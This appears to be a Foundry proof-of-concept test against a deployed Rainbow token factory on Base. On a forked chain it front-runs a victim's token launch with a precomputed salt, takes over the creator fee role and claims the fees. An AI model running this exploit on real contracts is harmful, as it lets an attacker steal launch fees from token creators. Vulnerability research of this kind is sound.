// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.25;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function envUint(string calldata) external view returns (uint256);
    function prank(address sender) external;
    function deal(address who, uint256 newBalance) external;
    function expectRevert() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; }
interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient; uint256 amountIn;
        uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}
interface IRainbowFactory {
    struct FeeConfig {
        uint16 creatorLPFeeBps; uint16 protocolBaseBps; uint16 creatorBaseBps; uint16 airdropBps;
        bool hasAirdrop; address feeToken; address creator;
    }
    function predictTokenAddress(address creator, string memory name, string memory symbol, bytes32 merkleroot, uint256 supply, bytes32 salt) external view returns (address);
    function launchRainbowSuperToken(string memory name, string memory symbol, bytes32 merkleroot, uint256 supply, int24 initialTick, bytes32 salt, address creator) external returns (address);
    function tokenFeeConfig(address) external view returns (uint16,uint16,uint16,uint16,bool,address,address);
    function collectFees(address token) external;
    function claimCreatorFees(address token, address recipient) external;
    function claimProtocolFees(address token, address recipient) external;
}

contract RainbowFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FACTORY = 0x48033c4a1c834AA1aEf91ef6FBfa8fD68fb54229;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant SWAP_ROUTER = 0x2626664c2603336E57B271c5C0b26F421741e481;
    address constant ATTACKER = address(0xA11CE);
    address constant VICTIM = address(0xB0B);
    address constant TRADER = address(0xCAFE);
    address constant LATEST_LAUNCH_TOKEN = 0x3Af92c97F9B25F1092CFb6D4479Fd79D7879D02A;
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function _findSalt(address creator, string memory name, string memory symbol, uint256 supply) internal view returns (bytes32, address) {
        for (uint256 i = 0; i < 100000; i++) {
            bytes32 s = bytes32(i);
            address p = IRainbowFactory(FACTORY).predictTokenAddress(creator, name, symbol, bytes32(0), supply, s);
            if (p != address(0) && p < WETH) return (s, p);
        }
        revert("no salt");
    }

    function test_frontrun_bug_live_fresh() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), vm.envUint("PIN"));
        string memory name = "Hijack Test";
        string memory symbol = "HIJ";
        uint256 supply = 1_000_000_000e18;
        int24 initialTick = -160000;
        (bytes32 salt, address predicted) = _findSalt(VICTIM, name, symbol, supply);
        emit log_named_address("predicted", predicted);
        // attacker front-run
        vm.prank(ATTACKER);
        address token = IRainbowFactory(FACTORY).launchRainbowSuperToken(name, symbol, bytes32(0), supply, initialTick, salt, VICTIM);
        require(token == predicted, "addr mismatch");
        (, , , , , , address feeCreator) = IRainbowFactory(FACTORY).tokenFeeConfig(token);
        require(feeCreator == ATTACKER, "attacker not fee creator");
        emit log_named_uint("victim_token_alloc", IERC20(token).balanceOf(VICTIM));
        emit log_named_uint("attacker_token_alloc", IERC20(token).balanceOf(ATTACKER));
        // victim tx reverts
        vm.expectRevert();
        vm.prank(VICTIM);
        IRainbowFactory(FACTORY).launchRainbowSuperToken(name, symbol, bytes32(0), supply, initialTick, salt, VICTIM);
        // synthetic trader volume 2 ETH (attacker cannot force real volume)
        vm.deal(TRADER, 10 ether);
        vm.prank(TRADER);
        IWETH(WETH).deposit{value: 2 ether}();
        vm.prank(TRADER);
        IERC20(WETH).approve(SWAP_ROUTER, type(uint256).max);
        vm.prank(TRADER);
        ISwapRouter02(SWAP_ROUTER).exactInputSingle(ISwapRouter02.ExactInputSingleParams({
            tokenIn: WETH, tokenOut: token, fee: 10000, recipient: TRADER, amountIn: 2 ether, amountOutMinimum: 0, sqrtPriceLimitX96: 0
        }));
        IRainbowFactory(FACTORY).collectFees(token);
        uint256 w0 = IERC20(WETH).balanceOf(ATTACKER);
        uint256 t0 = IERC20(token).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IRainbowFactory(FACTORY).claimCreatorFees(token, ATTACKER);
        emit log_named_uint("attacker_weth_fee", IERC20(WETH).balanceOf(ATTACKER) - w0);
        emit log_named_uint("attacker_token_fee", IERC20(token).balanceOf(ATTACKER) - t0);
    }

    function test_existing_token_claim_forbidden() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), vm.envUint("PIN"));
        (,,, ,, , address creator) = IRainbowFactory(FACTORY).tokenFeeConfig(LATEST_LAUNCH_TOKEN);
        emit log_named_address("latest_token_creator", creator);
        vm.expectRevert();
        vm.prank(ATTACKER);
        IRainbowFactory(FACTORY).claimCreatorFees(LATEST_LAUNCH_TOKEN, ATTACKER);
        vm.expectRevert();
        vm.prank(ATTACKER);
        IRainbowFactory(FACTORY).claimProtocolFees(LATEST_LAUNCH_TOKEN, ATTACKER);
    }
}
